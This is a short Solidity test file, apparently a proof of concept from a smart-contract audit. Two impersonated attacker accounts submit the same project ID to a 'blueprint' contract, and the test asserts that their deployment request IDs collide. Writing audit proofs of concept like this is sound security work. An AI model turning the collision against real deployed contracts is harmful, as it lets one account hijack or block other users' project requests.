// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker1 = address(0xB0B1);
        address attacker2 = address(0xB0B2);
        bytes32 pid = bytes32(uint256(0x1234));
        string memory proposal = "same-proposal";
        string memory url1 = "https://attacker1.example";
        string memory url2 = "https://attacker2.example";

        vm.prank(attacker1);
        bytes32 req1 = blueprint.createProjectIDAndDeploymentRequest(pid, proposal, url1);

        vm.prank(attacker2);
        try blueprint.createProjectIDAndDeploymentRequest(pid, proposal, url2) returns (bytes32 req2) {
            assertEq(req1, req2, "requestIDs should collide across accounts");
        } catch {
            assertTrue(false, "second account could not submit the same projectId");
        }
    }
}
